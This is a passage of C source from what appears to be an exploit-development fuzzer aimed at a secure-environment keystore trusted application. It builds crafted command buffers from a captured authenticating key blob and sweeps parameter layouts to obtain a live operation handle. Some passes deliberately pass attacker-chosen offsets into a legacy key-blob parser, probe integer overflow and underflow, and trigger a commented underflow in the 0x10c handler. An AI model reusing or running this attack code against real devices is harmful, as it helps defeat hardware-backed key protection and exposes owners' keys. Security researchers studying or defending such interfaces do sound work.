        for (uint32_t off = 0; off <= maxoff && !*aborted && !live; off += 4) {
            static const uint32_t tags[4] = {0x10000002, 0x20000004, 0x20000006, 0x900003e9};
            static const uint32_t vals[4] = {0x20, 2, 0x40, 0};
            uint32_t koff = 0x18, ksize = 0x350;
            uint32_t poff = (koff + ksize + 3) & ~3u;
            uint32_t N = 4, voff = 12 * N;
            uint32_t iv_at = poff + voff;
            memset(sb, 0, sizeof(sb));
            put32(sb, 0, 0x10f);
            put32(sb, 4, 0);
            put32(sb, 8, koff); put32(sb, 0xc, ksize);
            put32(sb, 0x10, poff); put32(sb, 0x14, N);
            memcpy(sb + koff, g_appfile + off, ksize);
            {
                uint32_t q = poff;
                for (int pi = 0; pi < 4; pi++, q += 12) {
                    put32(sb, q, tags[pi]);
                    put32(sb, q + 4, pi == 3 ? voff : vals[pi]);
                    put32(sb, q + 8, pi == 3 ? 16 : 0);
                }
            }
            for (int i = 0; i < 16; i++) sb[iv_at + i] = (uint8_t)(0x60 + i);
            if (fuzz_send(h, o, sends, fails, 0x10f, 6100 + vn, 610 + vn,
                          sb, iv_at + 16) == -2) { *aborted = 1; break; }
            memcpy(&live, g_fuzz_rb + 0x10, 8);
            snprintf(ln, sizeof(ln), "== chain2 begin blobscan off=%#x status=%#x handle=%016llx\n",
                     off, g_fuzz_status, (unsigned long long)live);
            fprintf(o, "%s", ln); net_line(ln);
            fflush(o); fsync(2);
            if (g_fuzz_status != 0) live = 0;
            vn++;
        }
    }
    /* pass 18: the framework's actual V3 AES-CBC begin set: ALGORITHM,
       BLOCK_MODE, PADDING, NONCE (no PURPOSE/KEY_SIZE), for purposes 0/1. */
    {
        for (uint32_t pur = 0; pur < 2 && !*aborted && !live; pur++) {
            static const uint32_t tags[4] = {0x10000002, 0x20000004, 0x20000006, 0x900003e9};
            static const uint32_t vals[4] = {0x20, 2, 0x40, 0};
            uint32_t koff = 0x18, ksize = 0x350;
            uint32_t poff = (koff + ksize + 3) & ~3u;
            uint32_t N = 4, voff = 12 * N;
            uint32_t iv_at = poff + voff;
            memset(sb, 0, sizeof(sb));
            put32(sb, 0, 0x10f);
            put32(sb, 4, pur);
            put32(sb, 8, koff); put32(sb, 0xc, ksize);
            put32(sb, 0x10, poff); put32(sb, 0x14, N);
            memcpy(sb + koff, rbgen + 0x20, ksize);
            {
                uint32_t q = poff;
                for (int pi = 0; pi < 4; pi++, q += 12) {
                    put32(sb, q, tags[pi]);
                    put32(sb, q + 4, pi == 3 ? voff : vals[pi]);
                    put32(sb, q + 8, pi == 3 ? 16 : 0);
                }
            }
            for (int i = 0; i < 16; i++) sb[iv_at + i] = (uint8_t)(0x10 + i);
            if (fuzz_send(h, o, sends, fails, 0x10f, 6100 + vn, 610 + vn,
                          sb, iv_at + 16) == -2) { *aborted = 1; break; }
            memcpy(&live, g_fuzz_rb + 0x10, 8);
            snprintf(ln, sizeof(ln), "== chain2 begin fw pur=%#x status=%#x handle=%016llx\n",
                     pur, g_fuzz_status, (unsigned long long)live);
            fprintf(o, "%s", ln); net_line(ln);
            fflush(o); fsync(2);
            if (g_fuzz_status != 0) live = 0;
            vn++;
        }
    }
    /* pass 13: +4 sweep including the documented operation type 6, with the
       authenticating blob and the minimal AES-CBC params + NONCE. */
    {
        static const uint32_t w4v[] = {1, 2, 3, 4, 5, 6, 7, 8, 0x10, 0x100};
        for (size_t wi = 0; wi < sizeof(w4v) / sizeof(w4v[0]) && !*aborted && !live; wi++) {
            uint32_t koff = 0x18, ksize = 0x350;
            uint32_t poff = (koff + ksize + 3) & ~3u;
            uint32_t kb = pnum[3];
            uint32_t N = kb + 1;
            uint32_t voff = 12 * N;
            uint32_t iv_at = poff + voff;
            if (iv_at + 16 > sizeof(sb)) continue;
            memset(sb, 0, sizeof(sb));
            put32(sb, 0, 0x10f);
            put32(sb, 4, w4v[wi]);
            put32(sb, 8, koff); put32(sb, 0xc, ksize);
            put32(sb, 0x10, poff); put32(sb, 0x14, N);
            memcpy(sb + koff, rbgen + 0x20, ksize);
            {
                uint32_t q = poff;
                for (uint32_t pi = 0; pi < kb; pi++, q += 12) {
                    put32(sb, q, ptag[3][pi]); put32(sb, q + 4, pval[3][pi]);
                    put32(sb, q + 8, 0);
                }
                put32(sb, q, 0x900003e9); put32(sb, q + 4, voff); put32(sb, q + 8, 16);
            }
            for (int i = 0; i < 16; i++) sb[iv_at + i] = (uint8_t)(0x30 + i);
            if (fuzz_send(h, o, sends, fails, 0x10f, 6100 + vn, 610 + vn,
                          sb, iv_at + 16) == -2) { *aborted = 1; break; }
            memcpy(&live, g_fuzz_rb + 0x10, 8);
            snprintf(ln, sizeof(ln), "== chain2 begin w4n w4=%#x n=%#x status=%#x handle=%016llx\n",
                     w4v[wi], N, g_fuzz_status, (unsigned long long)live);
            fprintf(o, "%s", ln); net_line(ln);
            fflush(o); fsync(2);
            if (g_fuzz_status != 0) live = 0;
            vn++;
        }
    }
    /* pass 1: source/size matrix with each params set, +4 = 0 */
    for (size_t si = 0; si < sizeof(ksrc) / sizeof(ksrc[0]) && !*aborted && !live; si++) {
        for (int ps = 0; ps < 5 && !*aborted && !live; ps++) {
            uint32_t koff = 0x18, ksize = ksrc[si].size;
            uint32_t src = ksrc[si].off;
            if (src + ksize > sizeof(rbgen)) continue;
            uint32_t poff = (koff + ksize + 3) & ~3u;
            uint32_t N = pnum[ps];
            memset(sb, 0, sizeof(sb));
            put32(sb, 0, 0x10f);
            put32(sb, 4, 0);
            put32(sb, 8, koff); put32(sb, 0xc, ksize);
            put32(sb, 0x10, poff); put32(sb, 0x14, N);
            memcpy(sb + koff, rbgen + src, ksize);
            {
                uint32_t q = poff;
                for (uint32_t pi = 0; pi < N; pi++) {
                    put32(sb, q, ptag[ps][pi]); put32(sb, q + 4, pval[ps][pi]);
                    put32(sb, q + 8, 0); q += 12;
                }
            }
            if (fuzz_send(h, o, sends, fails, 0x10f, 6100 + vn, 610 + vn,
                          sb, poff + 12 * N) == -2) { *aborted = 1; break; }
            memcpy(&live, g_fuzz_rb + 0x10, 8);
            snprintf(ln, sizeof(ln), "== chain2 begin src%d/%#x ps%d size=%#x w4=%#x status=%#x handle=%016llx\n",
                     (int)si, src, ps, ksize, 0u, g_fuzz_status,
                     (unsigned long long)live);
            fprintf(o, "%s", ln); net_line(ln);
            fflush(o); fsync(2);
            if (g_fuzz_status != 0) live = 0;
            vn++;
        }
    }
    /* pass 3: params table at 0x18, keyblob after it (+8/+0xc point at the blob).
       Tests the "params base is fixed at cmd+0x18" reading of 0x4dc8. */
    {
        static const struct { uint32_t off, size; } p3src[] = {
            {0x20, 0x350}, {0x20, 0x370}, {0x20, 0x390}, {0x40, 0x370},
        };
        for (size_t si = 0; si < sizeof(p3src) / sizeof(p3src[0]) && !*aborted && !live; si++) {
            for (int ps = 0; ps < 5 && !*aborted && !live; ps++) {
                uint32_t N = pnum[ps];
                uint32_t poff = 0x18;
                uint32_t koff = (poff + 12 * N + 3) & ~3u;
                uint32_t ksize = p3src[si].size;
                if (koff + ksize > sizeof(sb)) continue;
                memset(sb, 0, sizeof(sb));
                put32(sb, 0, 0x10f);
                put32(sb, 4, 0);
                put32(sb, 8, koff); put32(sb, 0xc, ksize);
                put32(sb, 0x10, poff); put32(sb, 0x14, N);
                {
                    uint32_t q = poff;
                    for (uint32_t pi = 0; pi < N; pi++) {
                        put32(sb, q, ptag[ps][pi]); put32(sb, q + 4, pval[ps][pi]);
                        put32(sb, q + 8, 0); q += 12;
                    }
                }
                memcpy(sb + koff, rbgen + p3src[si].off, ksize);
                if (fuzz_send(h, o, sends, fails, 0x10f, 6100 + vn, 610 + vn,
                              sb, koff + ksize) == -2) { *aborted = 1; break; }
                memcpy(&live, g_fuzz_rb + 0x10, 8);
                snprintf(ln, sizeof(ln), "== chain2 begin pf src%d/%#x ps%d size=%#x koff=%#x status=%#x handle=%016llx\n",
                         (int)si, p3src[si].off, ps, ksize, koff, g_fuzz_status,
                         (unsigned long long)live);
                fprintf(o, "%s", ln); net_line(ln);
                fflush(o); fsync(2);
                if (g_fuzz_status != 0) live = 0;
                vn++;
            }
        }
    }
    /* pass 4: params entry-layout variants (stride 8/12/16, count in entries
       or words) on the authenticating blob response[0x20..0x370). */
    {
        static const uint32_t strides[] = {8, 12, 16};
        for (int vi = 0; vi < 3 && !*aborted && !live; vi++) {
            for (int cvi = 0; cvi < 2 && !*aborted && !live; cvi++) {
                for (int ps = 0; ps < 2 && !*aborted && !live; ps++) {
                    int pss = ps ? 4 : 0;
                    uint32_t N = pnum[pss];
                    uint32_t st = strides[vi];
                    uint32_t koff = 0x18, ksize = 0x350;
                    uint32_t poff = (koff + ksize + 3) & ~3u;
                    uint32_t count = (cvi == 0) ? N : N * (st / 4);
                    if (poff + N * st > sizeof(sb)) continue;
                    memset(sb, 0, sizeof(sb));
                    put32(sb, 0, 0x10f);
                    put32(sb, 4, 0);
                    put32(sb, 8, koff); put32(sb, 0xc, ksize);
                    put32(sb, 0x10, poff); put32(sb, 0x14, count);
                    memcpy(sb + koff, rbgen + 0x20, ksize);
                    {
                        uint32_t q = poff;
                        for (uint32_t pi = 0; pi < N; pi++, q += st) {
                            put32(sb, q, ptag[pss][pi]); put32(sb, q + 4, pval[pss][pi]);
                        }
                    }
                    if (fuzz_send(h, o, sends, fails, 0x10f, 6100 + vn, 610 + vn,
                                  sb, poff + N * st) == -2) { *aborted = 1; break; }
                    memcpy(&live, g_fuzz_rb + 0x10, 8);
                    snprintf(ln, sizeof(ln), "== chain2 begin st%d/%d ps%d cnt=%#x status=%#x handle=%016llx\n",
                             (int)vi, (int)st, ps, count, g_fuzz_status,
                             (unsigned long long)live);
                    fprintf(o, "%s", ln); net_line(ln);
                    fflush(o); fsync(2);
                    if (g_fuzz_status != 0) live = 0;
                    vn++;
                }
            }
        }
    }
    /* pass 5: keep the outer descriptor bytes in front of the auth pointer,
       so a derivation like "inner header at ptr-0x20/ptr-0x1c" can find them.
       Auth range is still response[0x20..0x370) in every variant. */
    {
        static const struct { uint32_t pre_off, pre_len, ptr_delta; } obj[] = {
            {0x00, 0x370, 0x20}, {0x04, 0x370, 0x1c},
            {0x00, 0x3c8, 0x20}, {0x04, 0x3c8, 0x1c},
        };
        for (size_t oi = 0; oi < sizeof(obj) / sizeof(obj[0]) && !*aborted && !live; oi++) {
            for (int ps = 0; ps < 2 && !*aborted && !live; ps++) {
                int pss = ps ? 4 : 0;
                uint32_t N = pnum[pss];
                uint32_t koff = 0x18 + obj[oi].ptr_delta;
                uint32_t ksize = 0x350;
                uint32_t boff = 0x18;
                uint32_t poff = (boff + obj[oi].pre_len + 3) & ~3u;
                if (boff + obj[oi].pre_len > sizeof(rbgen)) continue;
                if (poff + N * 12 > sizeof(sb)) continue;
                memset(sb, 0, sizeof(sb));
                put32(sb, 0, 0x10f);
                put32(sb, 4, 0);
                put32(sb, 8, koff); put32(sb, 0xc, ksize);
                put32(sb, 0x10, poff); put32(sb, 0x14, N);
                memcpy(sb + boff, rbgen + obj[oi].pre_off, obj[oi].pre_len);
                {
                    uint32_t q = poff;
                    for (uint32_t pi = 0; pi < N; pi++, q += 12) {
                        put32(sb, q, ptag[pss][pi]); put32(sb, q + 4, pval[pss][pi]);
                        put32(sb, q + 8, 0);
                    }
                }
                if (fuzz_send(h, o, sends, fails, 0x10f, 6100 + vn, 610 + vn,
                              sb, poff + N * 12) == -2) { *aborted = 1; break; }
                memcpy(&live, g_fuzz_rb + 0x10, 8);
                snprintf(ln, sizeof(ln), "== chain2 begin ob%d/%#x+%#x ps%d status=%#x handle=%016llx\n",
                         (int)oi, obj[oi].pre_off, obj[oi].pre_len, ps, g_fuzz_status,
                         (unsigned long long)live);
                fprintf(o, "%s", ln); net_line(ln);
                fflush(o); fsync(2);
                if (g_fuzz_status != 0) live = 0;
                vn++;
            }
        }
    }
    /* pass 6b runs FIRST: magic-present old-path blobs (benign offsets),
       because pass 6's wild offsets can fault the TA and end the cycle. */
    {
        static const uint32_t sel4[] = {0, 1, 2, 0x4B4D4B42};
        static const uint32_t sel0[] = {0, 0x4B4D4B42};
        for (int vi = 0; vi < 2 && !*aborted && !live; vi++) {
            for (size_t s4 = 0; s4 < 4 && !*aborted && !live; s4++) {
                for (size_t s0 = 0; s0 < 2 && !*aborted && !live; s0++) {
                    uint32_t koff = 0x18, ksize = 0x680;
                    uint32_t poff = (koff + ksize + 3) & ~3u;
                    uint32_t N = pnum[0];
                    if (poff + 12 * N > sizeof(sb)) continue;
                    memset(sb, 0, sizeof(sb));
                    put32(sb, 0, 0x10f);
                    put32(sb, 4, sel4[s4]);
                    put32(sb, 8, koff); put32(sb, 0xc, ksize);
                    put32(sb, 0x10, poff); put32(sb, 0x14, N);
                    put32(sb, koff, sel0[s0]);
                    put32(sb, koff + 4, 2 + (uint32_t)vi);
                    put32(sb, koff + 8, 0x20);
                    put32(sb, koff + 0x20, 0x4B4D4B42);
                    {
                        uint32_t q = poff;
                        for (uint32_t pi = 0; pi < N; pi++, q += 12) {
                            put32(sb, q, ptag[0][pi]); put32(sb, q + 4, pval[0][pi]);
                            put32(sb, q + 8, 0);
                        }
                    }
                    if (fuzz_send(h, o, sends, fails, 0x10f, 6100 + vn, 610 + vn,
                                  sb, poff + 12 * N) == -2) { *aborted = 1; break; }
                    memcpy(&live, g_fuzz_rb + 0x10, 8);
                    snprintf(ln, sizeof(ln), "== chain2 begin oldmagic v%d s4=%#x s0=%#x status=%#x handle=%016llx\n",
                             vi + 2, sel4[s4], sel0[s0], g_fuzz_status,
                             (unsigned long long)live);
                    fprintf(o, "%s", ln); net_line(ln);
                    fflush(o); fsync(2);
                    if (g_fuzz_status != 0) live = 0;
                    vn++;
                }
            }
        }
    }
    /* pass 6: legacy old-keyblob parser steering (0x17e3c): version {2,3}
       at blob+4 and key material at blob+u32[blob+8]; attacker offsets. */
    {
        static const uint32_t vers[] = {2, 3};
        static const uint32_t kofs[] = {
            0, 0x10, 0x18, 0x20, 0x40, 0x100, 0x1000,
            0x7ffffff0, 0x80000000, 0xfffffff0, 0xffffffc0,
        };
        static const uint32_t blens[] = {0x40, 0x100};
        for (size_t vi = 0; vi < 2 && !*aborted && !live; vi++) {
            for (size_t oi = 0; oi < sizeof(kofs) / sizeof(kofs[0]) && !*aborted && !live; oi++) {
                for (size_t bi = 0; bi < 2 && !*aborted && !live; bi++) {
                    uint32_t koff = 0x18, ksize = blens[bi];
                    uint32_t poff = (koff + ksize + 3) & ~3u;
                    uint32_t N = pnum[0];
                    if (poff + 12 * N > sizeof(sb)) continue;
                    memset(sb, 0, sizeof(sb));
                    put32(sb, 0, 0x10f);
                    put32(sb, 4, 0);
                    put32(sb, 8, koff); put32(sb, 0xc, ksize);
                    put32(sb, 0x10, poff); put32(sb, 0x14, N);
                    put32(sb, koff + 4, vers[vi]);
                    put32(sb, koff + 8, kofs[oi]);
                    {
                        uint32_t q = poff;
                        for (uint32_t pi = 0; pi < N; pi++, q += 12) {
                            put32(sb, q, ptag[0][pi]); put32(sb, q + 4, pval[0][pi]);
                            put32(sb, q + 8, 0);
                        }
                    }
                    if (fuzz_send(h, o, sends, fails, 0x10f, 6100 + vn, 610 + vn,
                                  sb, poff + 12 * N) == -2) { *aborted = 1; break; }
                    memcpy(&live, g_fuzz_rb + 0x10, 8);
                    snprintf(ln, sizeof(ln), "== chain2 begin old v%d off=%#x blen=%#x status=%#x handle=%016llx\n",
                             (int)vers[vi], kofs[oi], ksize, g_fuzz_status,
                             (unsigned long long)live);
                    fprintf(o, "%s", ln); net_line(ln);
                    fflush(o); fsync(2);
                    if (g_fuzz_status != 0) live = 0;
                    vn++;
                }
            }
        }
    }
    /* pass 6b: old-path blob that carries the magic 0x4B4D4B42 at the
       attacker-chosen source offset, with +4 selector candidates. */
    {
        static const uint32_t sel4[] = {0, 1, 2, 0x4B4D4B42};
        static const uint32_t sel0[] = {0, 0x4B4D4B42};
        for (int vi = 0; vi < 2 && !*aborted && !live; vi++) {
            for (size_t s4 = 0; s4 < 4 && !*aborted && !live; s4++) {
                for (size_t s0 = 0; s0 < 2 && !*aborted && !live; s0++) {
                    uint32_t koff = 0x18, ksize = 0x680;
                    uint32_t poff = (koff + ksize + 3) & ~3u;
                    uint32_t N = pnum[0];
                    if (poff + 12 * N > sizeof(sb)) continue;
                    memset(sb, 0, sizeof(sb));
                    put32(sb, 0, 0x10f);
                    put32(sb, 4, sel4[s4]);
                    put32(sb, 8, koff); put32(sb, 0xc, ksize);
                    put32(sb, 0x10, poff); put32(sb, 0x14, N);
                    put32(sb, koff, sel0[s0]);
                    put32(sb, koff + 4, 2 + (uint32_t)vi);
                    put32(sb, koff + 8, 0x20);
                    put32(sb, koff + 0x20, 0x4B4D4B42);
                    {
                        uint32_t q = poff;
                        for (uint32_t pi = 0; pi < N; pi++, q += 12) {
                            put32(sb, q, ptag[0][pi]); put32(sb, q + 4, pval[0][pi]);
                            put32(sb, q + 8, 0);
                        }
                    }
                    if (fuzz_send(h, o, sends, fails, 0x10f, 6100 + vn, 610 + vn,
                                  sb, poff + 12 * N) == -2) { *aborted = 1; break; }
                    memcpy(&live, g_fuzz_rb + 0x10, 8);
                    snprintf(ln, sizeof(ln), "== chain2 begin oldmagic v%d s4=%#x s0=%#x status=%#x handle=%016llx\n",
                             vi + 2, sel4[s4], sel0[s0], g_fuzz_status,
                             (unsigned long long)live);
                    fprintf(o, "%s", ln); net_line(ln);
                    fflush(o); fsync(2);
                    if (g_fuzz_status != 0) live = 0;
                    vn++;
                }
            }
        }
    }
    /* pass 2: +4 word sweep on the two most plausible whole-blob sources */
    {
        static const uint32_t w4s[] = {0x20, 0x2, 0x40, 0x80, 0x350, 0x370, 0x3c8};
        for (size_t si = 0; si < sizeof(w4src) / sizeof(w4src[0]) && !*aborted && !live; si++) {
            for (size_t wi = 0; wi < sizeof(w4s) / sizeof(w4s[0]) && !*aborted && !live; wi++) {
                uint32_t koff = 0x18, ksize = w4src[si].size;
                uint32_t src = w4src[si].off;
                if (src + ksize > sizeof(rbgen)) continue;
                uint32_t poff = (koff + ksize + 3) & ~3u;
                uint32_t N = pnum[2];
                memset(sb, 0, sizeof(sb));
                put32(sb, 0, 0x10f);
                put32(sb, 4, w4s[wi]);
                put32(sb, 8, koff); put32(sb, 0xc, ksize);
                put32(sb, 0x10, poff); put32(sb, 0x14, N);
                memcpy(sb + koff, rbgen + src, ksize);
                {
                    uint32_t q = poff;
                    for (uint32_t pi = 0; pi < N; pi++) {
                        put32(sb, q, ptag[2][pi]); put32(sb, q + 4, pval[2][pi]);
                        put32(sb, q + 8, 0); q += 12;
                    }
                }
                if (fuzz_send(h, o, sends, fails, 0x10f, 6100 + vn, 610 + vn,
                              sb, poff + 12 * N) == -2) { *aborted = 1; break; }
                memcpy(&live, g_fuzz_rb + 0x10, 8);
                snprintf(ln, sizeof(ln), "== chain2 begin src%d/%#x ps2 size=%#x w4=%#x status=%#x handle=%016llx\n",
                         (int)si, src, ksize, w4s[wi], g_fuzz_status,
                         (unsigned long long)live);
                fprintf(o, "%s", ln); net_line(ln);
                fflush(o); fsync(2);
                if (g_fuzz_status != 0) live = 0;
                vn++;
            }
        }
    }
    /* pass 14/15: independent blob oracles 0x109 (characteristics) and
       0x10c (export) with the authenticating blob; layouts inferred, swept.
       Runs last so a hang cannot cost the matrix above. */
    {
        static const struct { uint32_t cmd, a4, a8, ac, a10; } oc[] = {
            {0x109, 0x18, 0x350, 0x368, 3},
            {0x109, 0x350, 0x18, 0x368, 3},
            {0x109, 0x18, 0x350, 0x368, 9},
            {0x109, 0x18, 0x350, 0x18, 0x350},
            {0x109, 6, 0x350, 0x368, 3},
            {0x10c, 0x18, 0x350, 0x368, 3},
            {0x10c, 0x18, 0x18, 0x368, 3},
            {0x10c, 4, 0x350, 0x368, 3},
        };
        for (size_t oi = 0; oi < sizeof(oc) / sizeof(oc[0]) && !*aborted && !live; oi++) {
            uint32_t koff = 0x18, ksize = 0x350;
            uint32_t poff = (koff + ksize + 3) & ~3u;
            uint32_t N = pnum[0];
            memset(sb, 0, sizeof(sb));
            put32(sb, 0, oc[oi].cmd);
            put32(sb, 4, oc[oi].a4);
            put32(sb, 8, oc[oi].a8);
            put32(sb, 0xc, oc[oi].ac);
            put32(sb, 0x10, oc[oi].a10);
            put32(sb, 0x14, 0);
            memcpy(sb + koff, rbgen + 0x20, ksize);
            {
                uint32_t q = poff;
                for (uint32_t pi = 0; pi < N; pi++, q += 12) {
                    put32(sb, q, ptag[0][pi]); put32(sb, q + 4, pval[0][pi]);
                    put32(sb, q + 8, 0);
                }
            }
            if (fuzz_send(h, o, sends, fails, oc[oi].cmd, 6100 + vn, 610 + vn,
                          sb, poff + 12 * N) == -2) { *aborted = 1; break; }
            memcpy(&live, g_fuzz_rb + 0x10, 8);
            snprintf(ln, sizeof(ln), "== chain2 oracle cmd=%#x a4=%#x a8=%#x ac=%#x a10=%#x status=%#x r1=%#x r2=%#x r3=%#x\n",
                     oc[oi].cmd, oc[oi].a4, oc[oi].a8, oc[oi].ac, oc[oi].a10,
                     g_fuzz_status, ((uint32_t *)g_fuzz_rb)[1],
                     ((uint32_t *)g_fuzz_rb)[2], ((uint32_t *)g_fuzz_rb)[3]);
            fprintf(o, "%s", ln); net_line(ln);
            fflush(o); fsync(2);
            if (g_fuzz_status != 0) live = 0;
            vn++;
        }
    }
    /* pass 24: corrected 0x109/0x10c framing (RE section 33): the 0x109
       blob offset at +4 must be > 0x1b, so its header is 0x1c; 0x10c header
       0x20. Blob = response[0x20..0x370), params after it. */
    {
        static const struct { uint32_t cmd, koff, ksize, n; } ex[] = {
            {0x109, 0x1c, 0x350, 3}, {0x109, 0x1c, 0x350, 6},
            {0x109, 0x20, 0x350, 3}, {0x109, 0x1c, 0x3c8, 3},
            {0x10c, 0x20, 0x350, 3}, {0x10c, 0x20, 0x350, 6},
            {0x10c, 0x20, 0x644, 3}, {0x10c, 0x24, 0x350, 3},
        };
        for (size_t xi = 0; xi < sizeof(ex) / sizeof(ex[0]) && !*aborted && !live; xi++) {
            uint32_t koff = ex[xi].koff, ksize = ex[xi].ksize;
            uint32_t poff = (koff + ksize + 3) & ~3u;
            uint32_t N = ex[xi].n;
            if (poff + 12 * N > sizeof(sb) || 0x20 + ksize > sizeof(rbgen)) continue;
            memset(sb, 0, sizeof(sb));
            put32(sb, 0, ex[xi].cmd);
            put32(sb, 4, koff);
            put32(sb, 8, ksize);
            put32(sb, 0xc, poff);
            put32(sb, 0x10, N);
            memcpy(sb + koff, rbgen + 0x20, ksize);
            {
                uint32_t q = poff;
                for (uint32_t pi = 0; pi < N; pi++, q += 12) {
                    put32(sb, q, ptag[0][pi]); put32(sb, q + 4, pval[0][pi]);
                    put32(sb, q + 8, 0);
                }
            }
            if (fuzz_send(h, o, sends, fails, ex[xi].cmd, 6600 + vn, 660 + vn,
                          sb, poff + 12 * N) == -2) { *aborted = 1; break; }
            snprintf(ln, sizeof(ln), "== chain2 ex cmd=%#x koff=%#x size=%#x n=%u status=%#x r1=%#x r2=%#x\n",
                     ex[xi].cmd, koff, ksize, N, g_fuzz_status,
                     ((uint32_t *)g_fuzz_rb)[1], ((uint32_t *)g_fuzz_rb)[2]);
            fprintf(o, "%s", ln); net_line(ln);
            if (ex[xi].cmd == 0x109 && g_fuzz_status == 0) {
                for (int r = 0; r < 0x100; r += 16) {
                    int p2 = snprintf(ln, sizeof(ln), "== chr %02x:", r);
                    for (int j = 0; j < 16 && p2 < (int)sizeof(ln) - 4; j++)
                        p2 += snprintf(ln + p2, sizeof(ln) - p2, " %02x", g_fuzz_rb[r + j]);
                    snprintf(ln + p2, sizeof(ln) - p2, "\n");
                    fprintf(o, "%s", ln); net_line(ln);
                }
            }
            fflush(o); fsync(2);
            if (g_fuzz_status != 0) live = 0;
            vn++;
        }
    }
    /* pass 26: 0x109 header/params sensitivity. The blob bytes stay the
       authenticating 0x350 from rbgen+0x20; only the claimed params words
       (+0xc/+0x10), their offset, and the request length vary. If 0x109
       ignores params entirely, every in-bounds variant returns 0 with the
       same TLV; any status/write difference maps the parser. */
    {
        int h109 = (access("/data/local/tmp/h109_on", F_OK) == 0);
        static const struct { uint32_t koff, ksize, poff, N, clen, rk; } hs[] = {
            {0x1c, 0x350, 0x36c, 3, 0x390, 0},          /* baseline */
            {0x1c, 0x350, 0x36c, 0, 0x36c, 0},          /* N=0, no params sent */
            {0x1c, 0x350, 0x36c, 3, 0x36c, 0},          /* params claimed, absent */
            {0x1c, 0x350, 0,     3, 0x36c, 0},          /* poff=0 */
            {0x1c, 0x350, 0xffffff, 3, 0x36c, 1},       /* poff far out */
            {0x1c, 0x350, 0x36c, 0xffffffff, 0x36c, 1}, /* huge count */
            {0x1c, 0x350, 0x36c, 0x10000000, 0x36c, 1},
            {0x1c, 0x350, 0x1c,  3, 0x390, 1},          /* params over blob hdr */
            {0x1c, 0x350, 0x36d, 3, 0x393, 1},          /* unaligned poff */
            {0x1c, 0x350, 0x36c, 1, 0x378, 0},
            {0x1c, 0x350, 0x36c, 6, 0x3b4, 0},
            {0x20, 0x350, 0x370, 3, 0x394, 0},
        };
        for (size_t hi = 0; hi < sizeof(hs) / sizeof(hs[0]) && !*aborted && !live; hi++) {
            uint32_t koff = hs[hi].koff, ksize = hs[hi].ksize;
            uint32_t poff = hs[hi].poff, N = hs[hi].N, clen = hs[hi].clen;
            if (hs[hi].rk && !h109) continue;
            if (koff > sizeof(sb) - ksize || clen > sizeof(sb)) continue;
            memset(sb, 0, sizeof(sb));
            put32(sb, 0, 0x109);
            put32(sb, 4, koff);
            put32(sb, 8, ksize);
            put32(sb, 0xc, poff);
            put32(sb, 0x10, N);
            memcpy(sb + koff, rbgen + 0x20, ksize);
            if (poff == 0x36c && N <= 6) {
                for (uint32_t pi = 0; pi < N; pi++) {
                    put32(sb, poff + 12 * pi, ptag[0][pi]);
                    put32(sb, poff + 12 * pi + 4, pval[0][pi]);
                }
            }
            if (fuzz_send(h, o, sends, fails, 0x109, 8000 + (int)hi, 800 + (int)hi,
                          sb, clen) == -2) { *aborted = 1; break; }
            snprintf(ln, sizeof(ln), "== h109 koff=%#x size=%#x poff=%#x n=%u clen=%#x status=%#x\n",
                     koff, ksize, poff, N, clen, g_fuzz_status);
            fprintf(o, "%s", ln); net_line(ln);
            if (g_fuzz_status == 0) {
                for (int r = 0; r < 0x60; r += 16) {
                    int p2 = snprintf(ln, sizeof(ln), "== h109r %02x:", r);
                    for (int j = 0; j < 16 && p2 < (int)sizeof(ln) - 4; j++)
                        p2 += snprintf(ln + p2, sizeof(ln) - p2, " %02x", g_fuzz_rb[r + j]);
                    snprintf(ln + p2, sizeof(ln) - p2, "\n");
                    fprintf(o, "%s", ln); net_line(ln);
                }
            }
            fflush(o); fsync(2);
            if (g_fuzz_status != 0) live = 0;
            vn++;
        }
    }
    /* pass 27: 0x109 blob-offset/size arithmetic, no blind copy. The
       in-bounds variants reuse the authentic 0x350 blob; the out-of-range
       ones only exercise the header math (overflow/underflow) before the
       blob validator. */
    {
        static const struct { uint32_t koff, ksize, clen; } ba[] = {
            {0x1c, 0x34f, 0x36c}, {0x1c, 0x351, 0x36c}, {0x1c, 0x1, 0x36c},
            {0x1c, 0x0, 0x36c}, {0x1c, 0xffffffff, 0x36c},
            {0x1c, 0xfffffff0, 0x36c}, {0x1c, 0x80000000, 0x36c},
            {0x0,  0x350, 0x36c}, {0x1b, 0x350, 0x36c},
            {0xffffffff, 0x350, 0x36c}, {0xffffff00, 0x350, 0x36c},
            {0x10000000, 0x350, 0x36c},
        };
        int h109b = (access("/data/local/tmp/h109_on", F_OK) == 0);
        for (size_t bi = 0; h109b && bi < sizeof(ba) / sizeof(ba[0]) && !*aborted && !live; bi++) {
            uint32_t koff = ba[bi].koff, ksize = ba[bi].ksize;
            memset(sb, 0, sizeof(sb));
            put32(sb, 0, 0x109);
            put32(sb, 4, koff);
            put32(sb, 8, ksize);
            put32(sb, 0xc, 0x36c);
            put32(sb, 0x10, 0);
            if (koff <= sizeof(sb) - 0x350)
                memcpy(sb + koff, rbgen + 0x20, 0x350);
            if (fuzz_send(h, o, sends, fails, 0x109, 8100 + (int)bi, 810 + (int)bi,
                          sb, ba[bi].clen) == -2) { *aborted = 1; break; }
            snprintf(ln, sizeof(ln), "== ba109 koff=%#x size=%#x status=%#x\n",
                     koff, ksize, g_fuzz_status);
            fprintf(o, "%s", ln); net_line(ln);
            fflush(o); fsync(2);
            if (g_fuzz_status != 0) live = 0;
            vn++;
        }
    }
    /* pass 28: 0x10c small blob sizes. The 0x10c handler copies 0x120 bytes
       from cmd+bloboff regardless of the validated size and passes
       (size-0x120) downstream as a length; size < 0x120 underflows. Gated
       behind /data/local/tmp/h10c_on because it can hang the TA. */
    {
        int h10c = (access("/data/local/tmp/h10c_on", F_OK) == 0);
        static const uint32_t szs[] = {0x0, 0x1, 0x10, 0x100, 0x11f,
                                       0x120, 0x121, 0x200, 0x34f};
        for (size_t zi = 0; h10c && zi < sizeof(szs) / sizeof(szs[0]) &&
                           !*aborted && !live; zi++) {
            uint32_t koff = 0x20, ksize = szs[zi];
            uint32_t poff = koff + ksize, N = 0;
            uint32_t clen = koff + (ksize > 0x120 ? ksize : 0x120);
            if (clen > sizeof(sb)) continue;
            memset(sb, 0, sizeof(sb));
            put32(sb, 0, 0x10c);
            put32(sb, 4, koff);
            put32(sb, 8, ksize);
            put32(sb, 0xc, poff);
            put32(sb, 0x10, N);
            if (koff <= sizeof(sb) - 0x120)
                memcpy(sb + koff, rbgen + 0x20, 0x120);
            if (fuzz_send(h, o, sends, fails, 0x10c, 8200 + (int)zi, 820 + (int)zi,
                          sb, clen) == -2) { *aborted = 1; break; }
